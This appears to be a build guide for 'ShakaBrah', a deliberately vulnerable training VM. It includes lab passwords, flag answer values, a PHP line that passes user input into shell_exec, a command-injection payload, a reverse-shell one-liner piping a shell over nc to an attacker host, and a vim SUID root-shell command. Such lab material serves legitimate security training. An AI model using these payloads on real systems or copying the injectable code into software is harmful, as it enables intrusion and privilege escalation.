# ShakaBrah - OffSec-Style Attack Lab Build Instructions

## Overview

**ShakaBrah** is a vulnerable Ubuntu 18.04 LTS virtual machine designed for offensive security training. It features two primary attack vectors:

1. **OS Command Injection** - A PHP web application with unsanitized input
2. **Misconfigured SUID Binary** - Vim binary with SUID bit set for privilege escalation

### Lab Details

| Property | Value |
|----------|-------|
| **OS** | Ubuntu 18.04 LTS |
| **Hostname** | shakabrah |
| **Point Value** | 5 |
| **CPU** | 1 CPU |
| **Memory** | 1GB |
| **Disk** | 10GB |
| **Firewall** | Enabled (iptables) |
| **IPv6** | Disabled |
| **NTP** | Off |
| **Auto Updates** | Off |

### User Accounts

| Username | Password | Privilege Level |
|----------|----------|-----------------|
| root | CowabungaItsTimeToSurf991 | Administrator |
| dylan | CatchThatWaveMyDude751 | Low Privilege |

### Flags

| Flag | Location | Value |
|------|----------|-------|
| local.txt | /home/dylan/local.txt | 9f1642b69b2a23aca3c5863e3f1ffd92 |
| proof.txt | /root/proof.txt | ca742c7ad27d517527f49531c02f76b8 |

---

## Prerequisites

Before building the ShakaBrah VM, ensure you have:

1. **Virtualization Platform**: VMware Workstation, VMware Fusion, VirtualBox, or KVM/QEMU
2. **Ubuntu 18.04 LTS ISO**: Download from https://releases.ubuntu.com/18.04/
3. **Build Files**: 
   - `build.sh`
   - `shakabrah-vulnerable-site.tar.gz`
4. **Network Connectivity**: The VM needs internet access during build for package installation

---

## Step-by-Step Build Guide

### Step 1: Create New Virtual Machine

1. Open your virtualization software
2. Create a new virtual machine
3. Select "Installer disc image file (iso)" and browse to Ubuntu 18.04 LTS ISO
4. Configure VM settings:
   - **Name**: ShakaBrah
   - **CPU**: 1 processor
   - **Memory**: 1024 MB (1GB)
   - **Hard Disk**: 10GB (VDI/VMDK format)
   - **Network Adapter**: NAT or Bridged (must have internet access)

### Step 2: Install Ubuntu 18.04 LTS

1. Start the VM and boot from the ISO
2. Select "Install Ubuntu"
3. Choose your language and keyboard layout
4. Select "Normal installation" (no GUI required, but either works)
5. **Important**: Do NOT enable automatic updates during installation
6. Create a temporary user (will be removed by build script)
7. Complete the installation and reboot
8. Log in with the user you created

### Step 3: Prepare the Build Environment

1. Open a terminal and become root:
   ```bash
   sudo -i
   ```

2. Navigate to the root home directory:
   ```bash
   cd /root
   ```

3. Copy the build files to `/root`:
   ```bash
   # If files are on host, use SCP, shared folder, or drag-and-drop
   cp /path/to/build.sh /root/
   cp /path/to/shakabrah-vulnerable-site.tar.gz /root/
   ```

4. Make the build script executable:
   ```bash
   chmod +x build.sh
   ```

### Step 4: Execute the Build Script

Run the build script as root:

```bash
./build.sh
```

The script will perform the following actions:

1. Install utilities (net-tools, vim, open-vm-tools)
2. Install Apache2 and PHP
3. Deploy the vulnerable web application
4. Configure SUID bit on vim binary
5. Set up iptables firewall rules
6. Disable IPv6
7. Set hostname to "shakabrah"
8. Create user account "dylan"
9. Disable bash history
10. Enable root SSH login
11. Set passwords for root and dylan
12. Place flags (local.txt and proof.txt)
13. Clean up logs and artifacts

**Expected Output:**
```
[+] Building ShakaBrah
[+] OS: Ubuntu 18.04 LTS
[+] Author: Offensive Security Labs Team
[+] Date: 2020-08-14
[+] Point Value: 5
[+] Installing utilities
[+] Configuring first vector
[+] Installing Apache and PHP
[+] Creating vulnerable website
[+] Enabling Apache
[+] Configuring second vector
[+] Modifying permissions for vim
[+] Configuring firewall
[+] Installing iptables
[+] Applying inbound firewall rules
[+] Applying outbound firewall rules
[+] Saving firewall rules
[+] Disabling IPv6
[+] Configuring hostname
[+] Creating users if they don't already exist
[+] Disabling history files
[+] Enabling root SSH login
[+] Setting passwords
[+] Dropping flags
[+] Cleaning up
```

### Step 5: Post-Build Configuration

1. **Shutdown the VM**:
   ```bash
   shutdown now
   ```

2. **Remove Installation Media**: Ensure the Ubuntu ISO is disconnected from the VM

3. **Network Settings**: 
   - For isolated lab: Use Host-Only or NAT Network
   - For attack practice: Use Bridged or NAT with port forwarding

4. **Take a Snapshot**: Create a clean snapshot before starting attacks

### Step 6: Verify the Build

Start the VM and verify:

1. **Check hostname**:
   ```bash
   hostname
   # Should return: shakabrah
   ```

2. **Test web application** (from attacker machine):
   ```bash
   curl http://<shakabrah-ip>/
   # Should return the Connection Tester HTML form
   ```

3. **Test SSH access**:
   ```bash
   ssh root@<shakabrah-ip>
   # Password: CowabungaItsTimeToSurf991
   ```

4. **Verify flags exist**:
   ```bash
   # As root
   cat /root/proof.txt
   # Should show: ca742c7ad27d517527f49531c02f76b8
   
   # As dylan
   ssh dylan@<shakabrah-ip>
   cat /home/dylan/local.txt
   # Should show: 9f1642b69b2a23aca3c5863e3f1ffd92
   ```

5. **Verify SUID on vim**:
   ```bash
   ls -la /usr/bin/vim.basic
   # Should show: -rwsr-xr-x (note the 's' in permissions)
   ```

---

## Vulnerability Summary

### Vector 1: OS Command Injection

**Location**: Web application at `/var/www/html/index.php`

**Vulnerability**: The PHP code concatenates user input directly into a shell command without sanitization:

```php
echo shell_exec("ping -c 4 " . $_GET["host"]);
```

**Exploitation**: Inject commands using shell metacharacters:
- Payload: `; id`
- Reverse shell: `;rm -f /tmp/x; mkfifo /tmp/x; /bin/sh -c "cat /tmp/x | /bin/sh -i 2>&1 | nc <attacker-ip> 80 > /tmp/x"`

### Vector 2: SUID Binary Misconfiguration

**Location**: `/usr/bin/vim.basic`

**Vulnerability**: Vim binary has SUID bit set, allowing execution with owner (root) privileges

**Exploitation**: 
```bash
/usr/bin/vim.basic -c ':py3 import os; os.setuid(0); os.execl("/bin/bash", "/bin/bash")'
```

This spawns a root shell by leveraging Python's os module to change UID to 0.

---

## Firewall Configuration

### Inbound Rules (Allowed)
- Loopback interface (lo)
- Established/Related connections
- SSH (port 22)
- HTTP (port 80)
- ICMP Echo Request/Reply

### Outbound Rules (Allowed)
- Loopback interface (lo)
- SSH (port 22)
- DNS (port 53 TCP/UDP)
- HTTP (port 80)
- ICMP Echo Request/Reply

All other traffic is dropped by default.

---

## Troubleshooting

### Issue: Build script fails during package installation
**Solution**: Ensure VM has internet connectivity. Check with `ping 8.8.8.8`

### Issue: Cannot access web application
**Solution**: 
1. Verify Apache is running: `systemctl status apache2`
2. Check firewall: `iptables -L -n`
3. Verify files exist: `ls -la /var/www/html/`

### Issue: SSH connection refused
**Solution**:
1. Check SSH service: `systemctl status ssh`
2. Verify port 22 is allowed: `iptables -L INPUT -n | grep 22`
3. Check sshd_config: `grep PermitRootLogin /etc/ssh/sshd_config`

### Issue: SUID bit not set on vim
**Solution**: Manually set it: `chmod u+s /usr/bin/vim`

### Issue: Flags missing
**Solution**: Re-run the flag creation commands from build.sh lines 107-111

---

## Security Notes

⚠️ **WARNING**: This VM contains intentional vulnerabilities and should ONLY be used in:
- Isolated lab environments
- Private networks
- Authorized penetration testing practice

**DO NOT** expose this VM to:
- Public networks
- Production environments
- Any network where unauthorized access could occur

---

## Additional Resources

- [Exploitation Walkthrough](walkthrough.md) - Complete step-by-step exploitation guide
- [Original Build Script](build.sh) - Reference implementation
- [Offensive Security](https://www.offensive-security.com/) - Official OSCP training

---

## License

This lab is based on the ShakaBrah demo repository by Offensive Security Labs Team.
See LICENSE file for details.
